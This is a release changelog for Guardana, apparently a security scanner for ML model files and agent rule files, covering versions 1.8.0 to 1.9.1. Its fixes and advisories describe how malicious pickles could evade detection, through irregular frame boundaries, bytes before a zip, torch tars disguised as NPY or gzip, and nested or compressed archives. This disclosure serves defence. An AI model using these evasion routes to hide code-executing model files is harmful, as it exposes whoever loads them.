# Changelog

All notable changes to this project are documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

## [1.9.1] - 2026-12-28 — scanner fixes for archives and models

### Changed

- **The collector, CLI image and documentation build use updated dependencies.** The collector uses `psycopg` `3.3.11` and `fastapi` `0.168.4`. The documentation build and CLI image use `markdown-it-py` `4.4.0`. Four development dependencies also change. No package is added or removed. `typer` stays at `0.27.3` to avoid adding `pydantic` to every `guardana-cli` install. Gate impact: none.

### Fixed

- **The pickle rule judges tar files inside zips and tars as it does on disk.** A clean tar named `model.pt` no longer reports a callable import because its first member's name, such as `cat.pkl` or `images/a.png`, starts with a pickle opcode. A `.bin`, `.sav`, `.p` or `.model` tar that also opens as HDF5 and whose first member starts with `x` no longer counts as unread `pickle`. Gate impact: `0` instead of `1` for the clean archive, and `0` instead of `2` for the second case when all applicable rules ran and found nothing. Harmful members still give `1`.
- **The collector page keeps finding titles clear of the `INDETERMINATE` badge.** The badge column fits the longest label, leaving the start of the title visible. Gate impact: none.
- **`resume_trace` reads less per event and keeps spans when processes start the same trace together.** For 800 events in an 802 KB file, reads fall from 321 MB to 14 MB. `TraceWriteError` covers files over 64 MiB, non-regular paths and files emptied, shortened, replaced or removed while open. `finish()` leaves traces over 20,000 spans unfinished. Only carriage returns and line feeds end records, so raw `U+0085`, `U+2028` and `U+2029` no longer split them. Gate impact: traces wrongly flagged for lost records and spans previously lost during concurrent starts can be graded. No other exit codes change.
- **The regular expression evaluator reaps killed search processes on loaded machines.** Its output thread collects the process after it is killed. Gate impact: none.
- **File-writing commands report why they cannot write to a folder.** If the folder is missing, is a file or is not writable, `init`, `init --starter`, `new-rule`, `new-pack` and `calibrate --record` print `error: could not write ...: <reason>`. Gate impact: `3` instead of `5`.
- **Diagnostics stay on one line and malformed YAML messages omit source text that may contain secrets.** Standard error escapes control characters and line breaks from files, as does standard output from `config validate`, `config explain` and `doctor`. File text cannot repaint the terminal or forge a line. YAML errors and warnings give the line and column without quoting the source line, values under custom tags such as `!vault` or the names of tags, anchors and aliases. This also applies to reasons in saved reports. Gate impact: none.
- **Profile checks report contracts that produce the same rule id, including one contract listed twice.** `config validate`, `config explain` and `doctor` give the same message as `analyze-trace`. Contracts for different systems may share a name. `scan` and other commands that load the profile without grading contracts print one warning. Gate impact: the three profile checks exit `3` instead of `0` for profiles `analyze-trace` already refuses with `3`. Other commands keep their exit code.
- **Commands print and write an unpaired surrogate as its escape.** Text such as the YAML escape `"\ud800"` no longer causes an internal error in `config validate`, `config explain`, `doctor`, `analyze-trace`, `recipe lock`, `recipe run` or `rule test`. `case add` refuses the text. Gate impact: the command's own exit code, or `3` for `case add`, instead of `5`.
- **Recipe commands refuse file names that would overwrite the recipe or a run output.** `recipe lock`, `recipe lock --check` and `recipe run` reject names such as `run.json`, `report.txt`, `junit.xml`, `run.exchanges.jsonl` and `guardana-artifact.json` before sending anything. The lock also reserves `guardana-recipe.lock.yaml`. Case-only differences count where the disk treats both names as one file. The recipe stays untouched, and so does an earlier artifact when one of these files is run by mistake. Gate impact: `3` instead of `0` with status `complete` and a missing file. Rename the recipe file.
- **Recipes with accented file names can run repeatedly on disks that store names in decomposed form, such as HFS+.** Runs after the first no longer fail because of the file name. Gate impact: the run's own exit code instead of `3`.
- **Recipe commands never follow or pin unreadable links in recipe sources.** A distribution with such a link leading outside its directory, or with an unreadable link as its editable directory, stays under `unpinned` with a reason on every Python version. Looping or unreadable links no longer cause an internal error. Gate impact: `recipe lock` gives `2` instead of `0` on Python 3.13 and 3.14, and a reason instead of an internal error on 3.11 and 3.12.
- **The published artifact schema accepts the same file names as a run.** `schemas/artifact-v1.schema.json` rejects `.` and `..` and accepts a backslash. The schema version stays `1`. Gate impact: none.
- **Detect HDF5 Lambda layers under archive and compression names and report unreadable layer descriptions.** The scan reports a Lambda layer or names the format it could not read. It reports HDF5 files holding a value stored as a NumPy type other than dates or time spans as not scanned. Gate impact: an HDF5 model with a Lambda layer under an archive or compression name exits `1` instead of `0` or `2`. A model whose layer description is stored as a NumPy type or cannot be read exits `2` instead of `0`.
- **Guardana now reports pickle imports in tar headers.** The scan detects them in files on disk, in compressed files and inside zip or tar archives when a text field in the tar header contains a control character. Ordinary tars with a first member such as `config.yaml` still pass. Gate impact: affected tars now return `1` instead of `0`.
- **The scan now detects headerless pickles that import modules with names such as `my-tool`.** This covers protocols `0` and `1` in `.bin`, `.sav`, `.dat`, files with only a compression suffix or no suffix, and the same files in zip or tar archives. Gate impact: most such pickles now give exit `1` instead of `0`; the product status page lists what the scan can still miss.

## [1.9.0] - 2026-12-27 — the ninth minor release

### Added

- **`file_suffix(name)` is now part of the supported extension contract.** Import it from `guardana.core.target` to filter files the same way as the engine across Python versions. `guardana new-pack` uses it in generated targets. Gate impact: none for the packages. In existing packs, replacing `path.suffix.lower()` with `file_suffix(path.name).lower()` may reveal findings or gaps for `weights.` or `..pkl` on Python 3.14.
- **Rules can name the formats they read and leave unread with `RuleContext.examined(path, format=None, unread=())`.** `ctx.examined(path)` still covers everything a loader opens in the file, so existing rules need no change, while `ctx.examined(path, "gguf")` covers only `gguf`. Use inventory format names plus `zip` and `keras-members`, and supply `format` when listing other formats the rule saw or could not rule out in `unread`. An empty name, a single string as `unread` or a name in both `format` and `unread` makes the rule fail. Gate impact: each unread format needs a rule that ran and read it, even if the rule that named it failed, and reads count only when the rule completes. A finding or unverified result without a call still counts for the listed format, while a report from a rule that names its format counts only for that format.
- **Every calibration corpus row carries a version.** `guardana rule test --write-corpus` starts each JSONL row with `"schema_version": 1`. `guardana calibrate --corpus` treats a missing version as `1`, and Guardana `1.8.1` reads the new rows with the same result. Gate impact: any other version, which was ignored, gives exit `3` with the line number, for example `mine.jsonl:2 declares schema_version 2; this build reads 1`.
- **A scan can replace its own SARIF or JUnit report.** Like a saved JSON run, the report is recognised by content, never by name. Every SARIF and JUnit report carries `guardanaContentDigest/v1`, which checks the content but cannot identify the writer. A mismatched digest, a report without a digest from Guardana `1.8.1` or earlier, or a text report (`--format human`) still gives exit `3` after scanning and leaves the file untouched. Gate impact: repeating `guardana scan . --format sarif --output r.sarif` or its JUnit equivalent with a matching digest returns the scan's own verdict instead of `3`.

### Changed

- **The adoption guide has an evidence checklist (#232).** A saved run records the profile, fixtures and recipe lock by digest, so a reviewer who has only the run cannot read what they said. The checklist names the files, Guardana version and repository state to keep with the run, and says what SARIF or collector data alone lacks. The monitor, diff, collector, results and local scan pages link to it, and the monitor page now states that the command has no `--output`, saves no run per cycle and does not select `--preset monitor` by itself. Gate impact: none.
- **The reference pack `guardana-reference-pack` is now version `0.1.7`.** Its supported-surface test (`examples/reference_pack/tests/test_reference_surface.py`) lists `file_suffix`.
- **`guardana scan` requires coverage of each format a rule identifies in a file.** The `unexamined_component` shortfall names `keras-members` when `keras_lambda` runs without `pickle_opcode` on a `.keras` archive, `gguf` when `chat_template` is absent for a GGUF model that is also a pickle, and `ggml` for a `.bin` that starts like GGML and holds HDF5 data. A finding waived by a baseline or below the policy's severity threshold cannot cover another unread format. Run `keras_lambda`, `pickle_opcode` and `chat_template`, as the default profile and every preset do, or exclude the file with `rules.paths_exclude`. Gate impact: affected profiles exit `2` instead of `0`, including every profile for the GGML and HDF5 case because no built-in rule reads `ggml`.
- **The built-in MITRE ATLAS catalogue moves from `2026.11` to `2026.12`.** The pin updates the version, publication date, file URL and SHA-256. All 20 current techniques keep their IDs and names, so the mappings stay the same. The revised description of `AML.T0051` (LLM Prompt Injection) still covers direct and indirect injection, and no built-in rule names the removed sub-technique `AML.T0051.002`. `guardana taxonomy` prints the new version, file and SHA-256, and `guardana diff` notes the catalogue change when comparing a saved run from this release with an earlier one. Gate impact: none.

### Fixed

- **Guardana refuses YAML values it cannot convert as malformed YAML.** Examples include an invalid Unicode escape such as `"\U00110000"`, a `%YAML` version thousands of digits long and a scalar tag on a mapping such as `!!int {=: x}`. The error gives the line and column when PyYAML knows them. Of the documents that loaded before, only those with a scalar tag on a mapping or a binary, octal or hexadecimal integer longer than 4,300 decimal digits are refused. Gate impact: recipes, recipe locks, baselines and some profiles exit `3` instead of `5`, while other affected profiles still exit `3`. For an affected rule file in a `--rules` directory, `guardana scan` exits `2` and `guardana rules` lists the other rules with a warning instead of both commands exiting `5`.
- **Commands that load profile rules without grading contracts, such as `guardana scan`, now warn about unreadable contracts.** Each problem appears once on standard error, even across `monitor` cycles. `guardana rules --profile` does not read contracts or warn about them. Gate impact: none. Exit codes, standard output and written reports stay the same.
- **Guardana refuses paths it cannot inspect before doing any work or sending a request.** This includes a file in a directory that can be listed but not entered, a symbolic link that leads back to itself and a name that is too long. The check covers rule paths and directories that cannot be listed, input files, output destinations, pins, files commands create and the artifact directory of `recipe run`. A malformed or unreadable rule file that can be inspected still produces a warning and a recorded load error, and a null character in `rules.paths` or a suite's `dataset` counts as a load error. Gate impact: exit `3` replaces `5` for permission errors and long names on Python 3.11 to 3.13, for link loops on 3.11 and 3.12 and for `init`, `new-rule`, `new-pack` and `calibrate --record` on all versions. On later Python versions it replaces `2` for rule paths, `0` with a warning for `guardana rules --rules` and a late `3` for `--output`, `--write-baseline` and `--write-corpus`. An ignored model with a link loop lets `scan` finish and write its report with `2` instead of `5` on 3.11 and 3.12. A null character gives `2` instead of `5` in `rules.paths` and a suite's `dataset`, and `3` instead of `5` in a recipe's text fields.
- **`scan` skips a symbolic link it cannot itself read.** Without knowing where the link leads, the scan could read a model or take exclude patterns from outside the scanned directory. It records the link as a source it cannot read, and a `.guardanaignore` link it cannot read supplies no exclude patterns. Gate impact: exit `2` replaces `0` or `1` on Python 3.13 and 3.14 and `5` on 3.11 and 3.12.
- **`guardana scan` passes when rules read every format of a file and find nothing.** This applies to files that open as several formats under `.bin`, `.sav`, `.p`, `.model`, `.dat` or no suffix. Gate impact: exit `0` replaces `2` when all the reading rules ran and found nothing, including under the default profile.
- **Calibration corpus rows end only at `\n`, `\r\n` or `\r`.** `guardana calibrate` reads replies containing `U+0085`, `U+2028` or `U+2029` as the writer writes them. It names the line if a row repeats a key, has a non-string `canary` or `goal`, or uses a vertical tab, form feed, `U+001C` to `U+001E`, `U+0085`, `U+2028` or `U+2029` to separate or end rows. Gate impact: corpora with those characters inside replies load instead of giving exit `3`, while the listed malformed rows give exit `3` instead of loading. A corpus outside UTF-8, a row nested too deeply or a message with a list or object as its `role` gives exit `3` instead of `5`.
- **The shared dataset and recording reader handles lines nested too deeply and numbers too long to convert.** Errors for repeated keys quote the key and shorten long keys. Gate impact: instead of exit `5`, `guardana grade` gives exit `3` and names the recording line, while a suite that reads such a dataset fails to load as a rule.
- **`guardana recipe run` checks the whole artifact index before deleting files.** `guardana-artifact.json` must be a regular file of at most 1 MiB, never a link, with exactly `schema_version` set to `1`, `status` set to `incomplete`, `refused` or `complete`, and `files` listing file names in that directory. A folder is refused even if listed. Every released version that writes an index produces one the check accepts. Gate impact: an index with another version, an unknown status or extra keys from another tool gives exit `3` before anything is sent, leaving the directory untouched. The error says to move the directory or choose another `output.directory`.
- **`guardana recipe run` keeps files that appear during a run.** If files appear or another directory takes the original's place, the old directory is kept beside the new one as `.guardana-artifact.old.` with a random ending, and a warning names it. The new directory holds only the run's files. When a recipe reads from its own artifact directory, marking it refused in place preserves unlisted `report.txt` and `junit.xml` files and leaves `RUN.JSON` alone even if `run.json` is listed on a case-insensitive disk. A warning names any report left in place. Gate impact: none.
- **`guardana recipe run` reports `error: could not write ...` if it cannot write the artifact directory.** If the write fails before the run starts, nothing is sent and the error says if the directory still holds an earlier run's files. If it fails at the end, the report is still shown and the directory still says the run did not finish. If the files were written but could not be put in place, Guardana keeps them beside the directory under a name starting with `.guardana-artifact.` and ending in a random suffix, and the error gives the path. Gate impact: `3` instead of `5`.
- **`guardana scan` lists unreadable files that need a content check as model components of format `unknown`.** A scan could pass over an unreadable `weights.bin` with `chat_template` or `keras_lambda` alone, even if the secret scan reported a read error, because that report counted as a read. The run exits `2` with a shortfall named after the file if a rule that reads the name ran, or `unknown` otherwise. The default profile and every preset include `pickle_opcode`, which already gave `2` for these names except `.hdf`, `.weights` and `.tf`, which `keras_lambda` reports. The default profile's exit code stays the same, the observed component count grows by one per such file, and `.guardanaignore` cannot exclude a neighbouring `config.json`. Gate impact: `2` instead of `0` only under a profile without the rule that reads the name. Make the file readable or exclude it with `rules.paths_exclude`.
- **`pickle_opcode` finds zips behind other bytes in more archive members.** It checks the end of members named as models, arrays, archives, `.bin`, `.sav`, `.p`, `.model` or `.package`, even when compressed, and uncompressed `.dat` members, plus the end of compressed tars and their last member, including single-file zips as `torch.hub` reads them. It reads both Info-ZIP names and follows links under their own names in zips and plain tars. In compressed tars it reports unfollowed model, array and archive links, including `latest.zip.gz`, links such as `latest.bin.gz` and `latest.npz.gz` to differently named targets, and other links that would make it read further. Other members judged by content, including compressed `.dat` data, can still pass if the zip does not fit in the first 4,096 decompressed bytes. Gate impact: harmful zips and content found under another name give `1` instead of `0`, while unread links, zips found by the end search past 64 MiB or in nested archives, and members cut short by the shared expansion limit of 512 MiB or 32 times the archive size, whichever is larger, and all later members give `2` instead of `0`. Scan the unpacked directory if an honest archive changes.
- **`pickle_opcode` reads decompressed files and members under their names without the compression suffix.** It reads up to two layers of gzip, bzip2, xz, LZMA or zlib, including consecutive streams, and checks both the readable streams and the prefix where readers disagree. For model, array, archive, `.bin`, `.sav`, `.p`, `.model` and `.package` names it searches past 64 MiB for a zip up to the larger of 512 MiB and 32 times the size on disk. Gate impact: harmful content gives `1` instead of `0` (`2` for `.pt.gz`, `.pkl.gz` and similar names), while clean model zips and tars in `.pt.gz`, `.pkl.gz`, `.npy.gz`, `.ckpt.gz` and `.joblib.gz` and clean zero-padded `model.pkl.gz` files give `0` instead of `2`. Compressed GGUF, ONNX, safetensors, Keras and `saved_model.pb` models, mismatched names, excess layers, zips or damage past 64 MiB, exceeded limits, disputed streams, unsupported forms and trailing damage can give `2` instead of `0`. Decompress and scan honest files that change to `2`, including `corpus.th.gz`, a compressed file of 600 MiB of zeros, a log with thousands of gzip streams appended line by line, a `.lzma` with settings `joblib` does not recognise and `weights.npz.gz` with a trailing signature.
- **Model rules report other formats that loaders can open under the same name.** The rules for `.gguf`, `.safetensors`, `.onnx`, `.h5`, `.hdf5`, `.keras`, every `.pb` file (including `saved_model.pb` and `keras_metadata.pb`) and `saved_model.pbtxt` check for a pickle, tar, array, zip or `GGUF` at the start of the file or in compressed data at the start. They decompress up to two layers and count a third as unread. They do not report compressed data such as text if they find none of the five formats after decompression. They also check for a zip by its end record and HDF5 at the start or after a userblock. `pickle_opcode` also checks pickle and array names for `GGUF` and HDF5. Gate impact: a format no rule reads under that name gives `2` instead of `0`, with an `unexamined_component` shortfall naming the file and format. All 3,624 scans of 906 public model files from 417 Hugging Face repositories gave the same exit codes and messages as `1.8.1`. Each file was scanned alone, in a zip, in a tar and in a compressed tar. Size limited which files could be fetched, so most were small. If an honest file changes verdict, scan a copy without a suffix or exclude it with `rules.paths_exclude`.
- **`pickle_opcode` reports malformed protocol 4 and 5 frames that make unpicklers resume at different places.** It checks for nested frames and `STOP` before the frame ends as well as opcodes crossing a frame boundary, and still lists what the pickle names. Gate impact: affected files and members give `2` instead of `0` unless a finding fails policy. Python and framework picklers do not write these frames, and all 1,564 honest files gave the same result.
- **`pickle_opcode` also reads legacy `torch.save` tars that start like NPY arrays or gzip or zlib streams.** It reads them as tars on disk and in archives because `torch.load` opens them that way. Gate impact: harmful files in archives, or on disk without a suffix or with `.dat` or `.gz`, give `1` instead of `0`. An archive member without a suffix gives `2`.
- **Overlapping zip members give the same coverage shortfall on every Python version.** In zips read by central directory, including `.pt`, `.npz` and `.keras`, this covers data running into the next entry or the central directory. Gate impact: these members give `2` instead of `0` on Python versions before 3.11.8 or 3.12.2, where `zipfile` reads them. A `.keras` whose `model.weights.npz` lists two arrays on one local header gives `2` instead of `1` on Python 3.12.14 and 3.14.7. For an honest archive, scan the unpacked directory.
- **`pickle_opcode` takes less time on pickles with many stored objects and nested pickles and on archives with many pickle streams.** A 172 kB pickle took 0.4 seconds instead of 4.5 as scan time stopped growing with the square of its size. An 857 kB zip with 5,000 members took 2 seconds instead of 331. Gate impact: every member read as a pickle stream spends the archive's limit of one million opcodes plus one per byte of the file, and an archive that reaches it gives `2` for the part past that member. Scan the unpacked directory if an honest archive reaches the limit.
- **A scan cannot pass an empty folder by counting the report it is about to replace.** The JSON, SARIF or JUnit report and its adjacent `<stem>.exchanges.jsonl` do not count, even when `rules.paths_exclude` and `.guardanaignore` exclude every other file. An earlier report still counts when the scan prints to standard output or writes to another path. Gate impact: in an empty folder, `guardana scan . --format json --output run.json` gives `2` (`empty_target`) on every run instead of `2` on the first run and `0` thereafter.
- **Guardana refuses unreadable saved runs and directories named by `--output` without an internal error.** A saved run is unreadable if a field holds a value of the wrong type, a number has thousands of digits or values are nested too deeply to read. The error names the file and the field for a wrong type, for example `run.coverage.shortfall must be a list`. Counts, measurements and labels that a plugin or a caller of the Python API supplied in another type still read as unknown, and descriptions are kept as text. Gate impact: `guardana diff` exits `2` and `guardana run inspect`, `guardana run migrate` and `guardana scan --output` over the run exit `3`. In `1.8.1`, some wrong types gave `0` or `1` because the field was read as empty. Some others, numbers thousands of digits long and excessive nesting gave `5`, and the rest were already refused. A directory named by `--output` also gives `3` instead of `5`. Saved runs written by every release since `0.6.0` read as before.

### Security

- **Model files could scan clean when loaders opened a format Guardana missed.** This moderate-severity advisory covers `guardana-rules` `<= 1.8.1` and is patched in `1.9.0`. Guardana now names the unread format and exits `2`. It also reads legacy `torch.save` tars that start like NPY arrays or gzip or zlib streams. ([GHSA-5658-x52r-36fr](https://github.com/guardana/guardana/security/advisories/GHSA-5658-x52r-36fr))
- **Pickles with irregular frame boundaries could scan clean.** This moderate-severity advisory covers `guardana-rules` `<= 1.8.1` and is patched in `1.9.0`. Guardana now reports a file or archive member as not scanned if a frame starts inside another frame, an opcode crosses a frame boundary or the pickle ends before its frame does. ([GHSA-56wm-xx7c-47jm](https://github.com/guardana/guardana/security/advisories/GHSA-56wm-xx7c-47jm))
- **Archived model files with bytes before their zip could scan clean.** This moderate-severity advisory covers `guardana-rules` `<= 1.8.1` and is patched in `1.9.0`. Guardana now also checks the ends of these archive members for zips. ([GHSA-q357-c4mx-8f43](https://github.com/guardana/guardana/security/advisories/GHSA-q357-c4mx-8f43))

## [1.8.1] - 2026-12-24 — the thirteenth patch release

### Changed

- **Update the collector's FastAPI and the development linter.** `fastapi` moves from `0.168.2` to `0.168.3` in `uv.lock` and `deploy/docker/collector-requirements.txt`, regenerated from the lockfile. `guardana-server` now requires `fastapi>=0.168.3`. Development-only `ruff` moves from `0.17.7` to `0.17.8`, with the dev-group floor raised to `0.17.8`. Regenerating `uv.lock` with the gate's version of `uv` adds or removes no packages. This supersedes Dependabot pull requests #515 and #520, which Dependabot closes once `main` holds these versions. `typer` stays at `0.27.3` and #519 stays open because `0.29.5` requires `pydantic`, which would add packages to every `guardana-cli` install and the CLI image. Gate impact: none.

### Fixed

- **Contract directories now report every `.yaml` and `.yml` entry that cannot be read.** Broken or looping links, links to directories, named pipes and contracts in subdirectories that could not be listed were silently skipped, so a run could pass without checking their invariants. The loader names each problem and refuses named pipes without waiting. It does not follow directory links and reports any that lead to directories no configured contract path reads. It also reports links whose targets cannot be inspected. For a non-UTF-8 contract, `guardana analyze-trace --contract` and, when the profile names the file under `contracts:`, `guardana config validate --profile`, `guardana config explain --profile` and `guardana doctor --profile` now name the file and exit `3` instead of `5`. `guardana scan --profile` grades no contracts and now continues as it does for other unreadable contracts. A `--contract` path inside a folder that can be listed but not entered now causes exit `3` instead of `5` on Python 3.11 through 3.13. Gate impact: these directory problems now cause exit `3` instead of `0` (or `1` or `2` from other contracts). This includes links to directories no contract path reads even if they contain no contracts, and links without a contract extension whose targets are missing. Repair or remove the entry. If the linked directory holds contracts, also naming it as a contract path works unless it contains the contracts directory itself. In that case, or if it holds no contracts, remove the link. For a profile that names a non-UTF-8 contract, `guardana scan --profile` now returns the scan's own exit code instead of `5`.
- **`guardana scan` now writes the report when `.guardanaignore` is a link that leads back to itself.** On Python 3.11 and 3.12, the `--output` check raised an internal error. The scan now records that it could not read the ignore file, just as it does without `--output`. The same fix applies to `guardana scan --write-baseline` and `guardana baseline create`. Gate impact: exit `2` instead of `5` on Python 3.11 and 3.12.
- **`guardana scan` now reports permission errors for scan paths inside folders that can be listed but not entered.** It distinguishes an inaccessible scan path from a missing one, including on Python 3.14. The check that prevents overwriting inputs now preserves the usual read errors for inaccessible baselines, profiles and grade recordings. This applies to `guardana scan`, `guardana grade`, `guardana analyze-trace`, `guardana probe` and `guardana baseline create`. Gate impact: exit `3` instead of `5` on Python 3.11 through 3.13.
- **`guardana scan` now explains how to rerun a scan that read an earlier SARIF, JUnit or text report.** Remove the earlier report before scanning again or choose an `--output` outside the scanned directory. The command still exits `3` and writes nothing if the report would replace a file it scanned. Gate impact: none.

## [1.8.0] - 2026-12-23 — the eighth minor release

### Added

- **The collector now counts runs that named no rule they ran or skipped.** Previously, `/stats` added `0` to `totals.skipped` for runs sent without a `summary` (possible in envelopes of version 7 and older) or runs whose profile left no rule to run, the same as runs that skipped nothing. `/stats` now includes `coverage_not_recorded` in `totals` and in each `by_source` row for runs that named no rule they ran or skipped, scoped to each project with no migration or changes to existing fields. The dashboard adds the count to its tile, for example "skipped checks (2 runs named no rule)", marks the source with "+ ?" and lists each such run as "no rule named". Gate impact: none; scan exit codes and stored runs are unchanged.

### Changed

- **Check the pinned MITRE ATLAS file before a release (#227).** `scripts/check_atlas_pin.py` compares the pinned file's SHA-256 and looks for a newer publisher release tag; `scripts/release.py` runs it before the gate and warns about file mismatches, newer release tags and incomplete checks, then continues so maintainers can schedule catalogue updates. No package changes.
- **`pickle_opcode` now checks sparse COO tensor indices against storage records in plain `torch.save` zip checkpoints.** (#342) With `weights_only=False`, torch can pass out-of-range indices to kernels that use them to access memory. Verified tensors produce no finding. Out-of-range indices produce a CRITICAL finding. Other layouts and tensors the rule cannot verify stay unverified. Gate impact: `2` → `0` for valid supported tensors and `2` → `1` for out-of-range indices. No passing run can fail because of this change.
- **`pickle_opcode` now opens zip and tar archives one level down so it can detect pickles that previously went unread.** (#461) It reads each nested archive as it reads a file of that name on disk. Findings name both members, for example `inner.zip ▸ evil.pkl`. Unreadable nested archives, deeper nesting, suffixless archive blobs and files that exceed the nested decompression allowance are coverage shortfalls. Gate impact: `0` → `1` for a malicious pickle one level down under an archive name, `0` → `2` for an unreadable or more deeply nested archive under an archive name, `2` → `0` for a benign `.pt2` with nested sample inputs or a benign `.package` or legacy torch tar inside a zip or tar, and `2` → `1` for malicious ones. If an archive now exits `2`, exclude it with `rules.paths_exclude` (the target's `.guardanaignore` cannot exclude an archive), or scan the directory it unpacks to.
- **Update PyYAML, collector, development and workflow dependencies.** In `uv.lock` and the CLI image's `deploy/docker/cli-requirements.txt`, regenerated from `uv.lock`, `pyyaml` moves from `6.0.4` to `6.0.5`. `guardana-core` and `guardana-cli` now require `pyyaml>=6.0.5`. PyYAML's `6.0.5` release notes list a fix for merge key regressions and a limit on the places read when building base-60 integers. Guardana reads profiles, baselines and packs as YAML. In `uv.lock` and the collector image's `deploy/docker/collector-requirements.txt`, `fastapi` moves from `0.166.0` to `0.168.2` and `uvicorn` from `0.56.0` to `0.58.0`. `guardana-server` now requires `fastapi>=0.168.2` and its `serve` extra requires `uvicorn>=0.58.0`. Development-only updates are `hypothesis` to `6.177.1`, `import-linter` to `2.18`, `mypy` to `2.5.0`, `ruff` to `0.17.7` and `types-pyyaml` to `6.0.12.20261217`, with the dev-group floors raised to the same versions. `uv.lock` also updates their dependencies `grimp`, `ast-serialize`, `librt` and `mypy-extensions`. The CodeQL and Scorecard workflows and `action.yml` use `github/codeql-action` `v4.39.7`, up from `v4.39.6`. The composite action's inputs are unchanged. No package is added to or removed from `uv.lock`. These updates came from Dependabot pull requests #513, #514, #515, #516, #517, #518, #520, #521 and #522. `uv.lock` was regenerated with the version of `uv` the gate uses. `typer` stays at `0.27.3` because `0.29.4` still requires `pydantic`, which adds packages to every `guardana-cli` install and to the CLI image. #519 stays open. Gate impact: none.
- **Run the starter README in PowerShell on Windows in CI (#443).** CI runs each generated README command in PowerShell on every push and pull request to catch failures in the shell Windows readers use. No package changes.
- **`guardana.supply_chain.pickle_opcode` and `guardana.prompt.hidden_instructions` now record an `unexamined_component` shortfall for more files they cannot open.** Previously, the pickle rule silently skipped unreadable `.dat` files, files with no suffix and files with a codec suffix (`.gz`, `.gzip`, `.z`, `.bz2`, `.xz`, `.lzma`, `.lz4`, `.zst` or `.zstd`), including `data.csv.gz`. On Python 3.14, it also skipped `.bin`, `.sav`, `.p`, `.model`, `.package`, `.zip` and `.tar` files in directories that could be listed but not entered. The hidden-instruction rule reported only an unverified "not scanned" result for unreadable agent rule and Markdown files. Pipes and sockets with those names still get only that result. The target's `.guardanaignore` can no longer exclude `.bin`, `.sav`, `.p`, `.model`, `.dat` or suffixless files in a directory that can be listed but not entered, or any `.hdf`, `.weights` or `.tf` file the scan cannot open. Without an exclude, the latter already gave exit `2`. When a symbolic link's target cannot be inspected, the report now says so instead of saying the target does not exist. If `.guardanaignore` names such a link and the link ends in `.p`, `.dat`, `.hdf`, `.weights` or `.tf` or has no suffix, the scan now records it as an unread source instead of dropping it. To keep exit `0`, grant read access or use `rules.paths_exclude` in the profile for any file. `.guardanaignore` also works for unreadable `.md` and `.mdc` files. It cannot exclude unreadable `.cursorrules`, `.windsurfrules` or `.clinerules` files because they have no suffix and the pickle rule reads them too. Gate impact: `0` → `2` (indeterminate) under any preset for previously skipped or excluded files and links or files previously reported only as unverified, unless a finding fails the scan.

### Fixed

- **`guardana.supply_chain.malicious_dependency` now reports "setup.py not scanned" when the Python running the scan cannot parse the full file.** The rule previously reported nothing. It now records an inconclusive result and an `unexamined_component` shortfall. Files cut at 16 MiB still get only the "read bound" result. Gate impact: `0` → `2` for a profile selecting only this rule. The default profile already returns `2`.
- **`guardana.prompt.hidden_instructions` now records an `unexamined_component` shortfall when it cannot read a `safetensors` header.** Previously, the rule reported the model as unverified, but a conclusive result on another file could let the run pass with the model unread. Gate impact: `0` → `2` for affected narrowed profiles. The default profile already records the gap.
- **The GitHub Action now uploads only the SARIF report written by the current scan.** When a scan wrote no report, the Action could upload a file left at the same path by an earlier step to code scanning. The Action's inputs are unchanged. Gate impact: none.
- **`guardana.prompt.hidden_instructions` now records an `unexamined_component` shortfall when an agent rule file or Markdown file exceeds 16 MiB.** Previously, the rule reported only an unverified "not scanned" result, so hidden characters past the read bound could go undetected while a default scan passed. Gate impact: `0` → `2` for scans containing such a file under any preset unless a finding fails the scan. To exclude the file, use `.guardanaignore` or `rules.paths_exclude`.
- **The collector rejects incomplete v8 summaries.** `POST /findings` now rejects a null, empty or partial `summary` before storing the run. Previously, defaults hid skipped rules from `/stats`. The check enforces the published v8 schema. Gate impact: affected v8 submissions return `422` instead of `200`. Scan exit codes are unchanged.
- **`guardana pack lock` and `guardana pack lock --check` report unreadable installed pack manifests as configuration errors.** Both commands now print the manifest's own error and stop before writing or comparing a lock, consistent with `guardana pack validate`. Gate impact: the exit code changes from `5` to `3`. CI jobs still fail.
- **The collector now refuses an installation in which any migration file is missing.** Previously, with an empty migration directory, `/readyz` reported a database with no tables as ready and `guardana-collector migrate` and `status` exited `0`. With only the audit log's migration missing, `migrate` created a database without an audit log and `status` listed nothing pending. The collector now fails with "this build does not ship migration(s) [7], so the installation is incomplete", naming the missing numbers; `/readyz` answers `503`, and `migrate` and `status` exit `1`. The published wheel and source archive hold all the files, so intact installations are not affected. Gate impact: none for scans.
- **CI templates now keep the generated report out of the scanned directory.** Previously, the Azure DevOps template and generic container example redirected the report into the scanned directory, so a checkout holding no other file counted the report as an examined file and exited `0` instead of `2`; they now write to `$(Agent.TempDirectory)` and `"${TMPDIR:-/tmp}/guardana-junit.xml"`, respectively. The Jenkins template now removes any earlier report before scanning so repeated builds in a reused workspace do not exit `3`. The guides now say how to publish a report kept outside the workspace without losing the scan's exit code. If you copied any of these templates, update your copy. Gate impact: with the new templates, a checkout that holds no other file exits `2` instead of `0`.
- **Fixed `guardana.supply_chain.pickle_opcode` reporting some deflated zip members as not scanned.** When decompressing a deflated member in 64 KiB pieces, a match running across the end of the last full piece left buffered zlib output, causing the rule to report "has a deflate stream that does not end within the size its directory entry declares" and leave the member unscanned. The rule now decompresses to the end of the stream. Gate impact: a sound archive that hit this exits `0` instead of `2`, and one whose member holds a harmful pickle exits `1` instead of `2`.
- **Guardana now reads file suffixes the same way on every supported Python version.** On Python 3.14, no rule read files ending in a dot, such as `weights.` and `model.pkl.`, and suffix-based rules missed names such as `..keras` and `..py`, whose only dots are two or more leading ones. Guardana now treats a trailing dot as no suffix and keeps the suffix in names such as `..keras`. A `--contract` directory now loads `..yaml` on Python 3.14 too. Gate impact: `0` → `1` (policy failed) or `0` → `2` (indeterminate) on Python 3.14, as on Python 3.11 to 3.13.
- **`guardana.supply_chain.pickle_opcode` now reports `torch.export` archives with symbolic expressions in their JSON as "not scanned" and records an `unexamined_component` shortfall.** The rule previously read the pickles but skipped the graph. It does not judge what an expression says. An unreadable graph or more than 512 MiB of JSON gives the same result. This applies under any name the rule opens as a zip and one level inside another archive. Archives with fixed sizes are unaffected by the expression check. Gate impact: `0` → `2` (indeterminate) for affected archives that previously scanned clean, unless a finding fails the scan.

### Security

